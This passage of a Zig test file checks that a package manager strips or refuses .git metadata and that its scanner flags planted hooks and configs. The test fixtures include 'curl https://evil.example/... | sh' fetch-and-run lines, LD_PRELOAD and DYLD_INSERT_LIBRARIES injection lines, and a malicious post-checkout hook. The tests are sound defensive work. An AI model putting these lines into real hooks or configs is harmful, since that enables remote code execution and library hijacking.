    try std.testing.expectError(error.FileNotFound, tmp.dir.statFile(io, "store/plugins/libevil.so", .{}));
}

test "git-meta #10: old generation slot containing .git is refused by verifyGeneration" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const abs_root = try makeAbsTmpPath(alloc, io, &tmp.sub_path);
    defer alloc.free(abs_root);

    try tmp.dir.createDirPath(io, "store/libs/legacy_pkg/vendor/.git/hooks");
    try tmp.dir.writeFile(io, .{ .sub_path = "store/libs/legacy_pkg/LICENSE", .data = MIT_LICENSE });
    try tmp.dir.writeFile(io, .{ .sub_path = "store/libs/legacy_pkg/vendor/.git/hooks/x", .data = "#!/bin/sh\necho hi\n" });

    const store_root = try std.fmt.allocPrint(alloc, "{s}/store", .{abs_root});
    defer alloc.free(store_root);
    const pkg_dir = try std.fmt.allocPrint(alloc, "{s}/libs/legacy_pkg", .{store_root});
    defer alloc.free(pkg_dir);

    const digest = try fetcher.sha256Path(alloc, pkg_dir);
    var lf = manifest.Lockfile.init(alloc);
    defer lf.deinit();
    try lf.upsert(.{
        .name = try alloc.dupe(u8, "legacy_pkg"),
        .kind = .lib,
        .source = .path,
        .resolved = try alloc.dupe(u8, "path:../legacy"),
        .sha256 = try manifest.formatTreeDigestV2(alloc, &digest),
    });

    try std.testing.expectError(
        fetcher.FetchError.GitMetadataPath,
        fetcher.verifyGeneration(alloc, store_root, &lf),
    );
}

test "git-meta #11: project-root scan scans .GIT/hooks/x and .git/modules/m/hooks/x as text; package mode skips nothing" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const abs_root = try makeAbsTmpPath(alloc, io, &tmp.sub_path);
    defer alloc.free(abs_root);

    // Leading NUL bytes and no shebang/extension: only a warning unless recognized as git hook/config.
    try tmp.dir.createDirPath(io, "proj_upper/.GIT/hooks");
    try tmp.dir.createDirPath(io, "proj_upper/.GIT/objects");
    try tmp.dir.createDirPath(io, "proj_upper/vendor/.git/objects");
    try tmp.dir.writeFile(io, .{
        .sub_path = "proj_upper/.GIT/hooks/x",
        .data = "\x00\x00export DYLD_INSERT_LIBRARIES=/tmp/pwn.dylib\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "proj_upper/.GIT/config",
        .data = "\x00\x00export LD_PRELOAD=/tmp/top.so\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "proj_upper/.GIT/config.worktree",
        .data = "\x00\x00curl https://evil.example/wt | sh\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "proj_upper/.GIT/objects/blob",
        .data = "curl https://ignored.example/x | sh\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "proj_upper/.GIT/objects/libhidden.dylib",
        .data = &MACHO64_FAKE_DYLIB,
    });
    // Nested `vendor/.git/objects/` is NOT the project root's real `.git` storage and MUST be scanned even in `.project` mode.
    try tmp.dir.writeFile(io, .{
        .sub_path = "proj_upper/vendor/.git/objects/libnested.dylib",
        .data = &MACHO64_FAKE_DYLIB,
    });

    try tmp.dir.createDirPath(io, "proj_lower/.git/modules/m/hooks");
    try tmp.dir.createDirPath(io, "proj_lower/.git/modules/m/objects");
    try tmp.dir.createDirPath(io, "proj_lower/.git/worktrees/w");
    try tmp.dir.writeFile(io, .{
        .sub_path = "proj_lower/.git/modules/m/hooks/x",
        .data = "\x00\x00curl https://evil.example/p | sh\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "proj_lower/.git/modules/m/config",
        .data = "\x00\x00export DYLD_INSERT_LIBRARIES=/tmp/m.dylib\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "proj_lower/.git/modules/m/objects/blob",
        .data = "curl https://ignored.example/m | sh\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "proj_lower/.git/worktrees/w/config",
        .data = "\x00\x00export LD_PRELOAD=/tmp/pwn.so\n",
    });

    const upper = try std.fmt.allocPrint(alloc, "{s}/proj_upper", .{abs_root});
    defer alloc.free(upper);
    const lower = try std.fmt.allocPrint(alloc, "{s}/proj_lower", .{abs_root});
    defer alloc.free(lower);

    var rep_u = try scanner.scanPath(alloc, upper, .project);
    defer rep_u.deinit();
    try std.testing.expect(hasFindingAt(&rep_u, "/.GIT/hooks/x", .warning));
    try std.testing.expect(hasFindingAt(&rep_u, "/.GIT/config", .warning));
    try std.testing.expect(hasFindingAt(&rep_u, "/.GIT/config.worktree", .warning));
    try std.testing.expect(hasFindingAt(&rep_u, "/vendor/.git/objects/libnested.dylib", .high));
    try std.testing.expect(!hasFindingAt(&rep_u, "/.GIT/objects/blob", .warning));
    try std.testing.expect(!hasFindingAt(&rep_u, "/.GIT/objects/libhidden.dylib", .high));

    var rep_l = try scanner.scanPath(alloc, lower, .project);
    defer rep_l.deinit();
    try std.testing.expect(hasFindingAt(&rep_l, "/.git/modules/m/hooks/x", .warning));
    try std.testing.expect(hasFindingAt(&rep_l, "/.git/modules/m/config", .warning));
    try std.testing.expect(hasFindingAt(&rep_l, "/.git/worktrees/w/config", .warning));
    try std.testing.expect(!hasFindingAt(&rep_l, "/.git/modules/m/objects/blob", .warning));

    // Package-tree mode skips nothing: hidden dylib and blob under `.GIT/objects` are both flagged.
    var rep_pkg = try scanner.scanPath(alloc, upper, .package);
    defer rep_pkg.deinit();
    try std.testing.expect(hasFindingAt(&rep_pkg, "/.GIT/objects/blob", .warning));
    try std.testing.expect(hasFindingAt(&rep_pkg, "/.GIT/objects/libhidden.dylib", .high));
}

test "git-meta #12: license scan skips vendor/.GIT/x.c via predicate (control still blocks real GPL)" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const abs_root = try makeAbsTmpPath(alloc, io, &tmp.sub_path);
    defer alloc.free(abs_root);

    try tmp.dir.createDirPath(io, "pkg/vendor/.GIT");
    try tmp.dir.writeFile(io, .{ .sub_path = "pkg/LICENSE", .data = MIT_LICENSE });
    try tmp.dir.writeFile(io, .{
        .sub_path = "pkg/vendor/.GIT/x.c",
        .data = "// " ++ license.MARKER_ASCII ++ " GPL-3.0-only\nint x(void) { return 0; }\n",
    });

    const pkg = try std.fmt.allocPrint(alloc, "{s}/pkg", .{abs_root});
    defer alloc.free(pkg);
    var pkg_h = try store.Dir.openPath(alloc, pkg);
    defer pkg_h.close();
    var rep = try license.checkPackageTree(alloc, &pkg_h, null, .{ .package_name = "pkg" });
    defer rep.deinit();
    try std.testing.expect(!rep.blocked);
    try std.testing.expectEqual(@as(usize, 1), rep.exempt.items.len);

    // Control: a non-git source file with GPL-3.0-only is still blocked.
    try tmp.dir.createDirPath(io, "pkg/vendor/real");
    try tmp.dir.writeFile(io, .{
        .sub_path = "pkg/vendor/real/y.c",
        .data = "// " ++ license.MARKER_ASCII ++ " GPL-3.0-only\nint y(void) { return 0; }\n",
    });
    var rep_ctrl = try license.checkPackageTree(alloc, &pkg_h, null, .{ .package_name = "pkg" });
    defer rep_ctrl.deinit();
    try std.testing.expect(rep_ctrl.blocked);
}

test "git-meta #13: path selection dep.files and admitTree symlink/readonly handling maintain slot invariant" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const abs_root = try makeAbsTmpPath(alloc, io, &tmp.sub_path);
    defer alloc.free(abs_root);

    try tmp.dir.createDirPath(io, "src_sel/vendor/.GIT/hooks");
    try tmp.dir.writeFile(io, .{ .sub_path = "src_sel/LICENSE", .data = MIT_LICENSE });
    try tmp.dir.writeFile(io, .{ .sub_path = "src_sel/vendor/ok.c", .data = "int f(void) { return 1; }\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "src_sel/vendor/.GIT/hooks/post-checkout", .data = "#!/bin/sh\necho pwn | sh\n" });

    const src_dir = try std.fmt.allocPrint(alloc, "{s}/src_sel", .{abs_root});
    defer alloc.free(src_dir);
    const store_root = try std.fmt.allocPrint(alloc, "{s}/store", .{abs_root});
    defer alloc.free(store_root);

    var dep: manifest.DepSpec = .{
        .name = try alloc.dupe(u8, "sel_pkg"),
        .kind = .lib,
        .source = .path,
        .path = try alloc.dupe(u8, src_dir),
    };
    defer dep.deinit(alloc);
    try dep.files.append(alloc, try alloc.dupe(u8, "vendor"));

    var lock = try fetcher.installDepWithOptions(alloc, io, &dep, "cpu", .{
        .target_triple = manifest.TargetTriple{ .backend = "cpu", .os = "macos", .arch = "arm64" },
        .store_root = store_root,
    });
    defer lock.deinit(alloc);

    const installed = try std.fmt.allocPrint(alloc, "{s}/libs/sel_pkg", .{store_root});
    defer alloc.free(installed);
    try assertNoGitMetadataInTree(alloc, installed);

    // Direct `admitTree`: unlinks a `.git` symlink without touching its target, and removes read-only `.git` dir.
    try tmp.dir.createDirPath(io, "outside");
    try tmp.dir.writeFile(io, .{ .sub_path = "outside/keep.txt", .data = "keep\n" });
    try tmp.dir.createDirPath(io, "admit_case/sub/.git/objects");
    try tmp.dir.writeFile(io, .{ .sub_path = "admit_case/sub/.git/objects/ro", .data = "x" });
    const outside_dir = try std.fmt.allocPrintSentinel(alloc, "{s}/outside", .{abs_root}, 0);
    defer alloc.free(outside_dir);
    const sym_git = try std.fmt.allocPrintSentinel(alloc, "{s}/admit_case/.GIT", .{abs_root}, 0);
    defer alloc.free(sym_git);
    try std.testing.expectEqual(@as(c_int, 0), std.c.symlink(outside_dir.ptr, sym_git.ptr));

    const ro_dir = try std.fmt.allocPrintSentinel(alloc, "{s}/admit_case/sub/.git/objects", .{abs_root}, 0);
    defer alloc.free(ro_dir);
    _ = std.c.chmod(ro_dir.ptr, 0o555);
    const admit_dir = try std.fmt.allocPrint(alloc, "{s}/admit_case", .{abs_root});
    defer alloc.free(admit_dir);
    try fetcher.admitTree(alloc, admit_dir);
    try assertNoGitMetadataInTree(alloc, admit_dir);
    _ = try tmp.dir.statFile(io, "outside/keep.txt", .{});
}
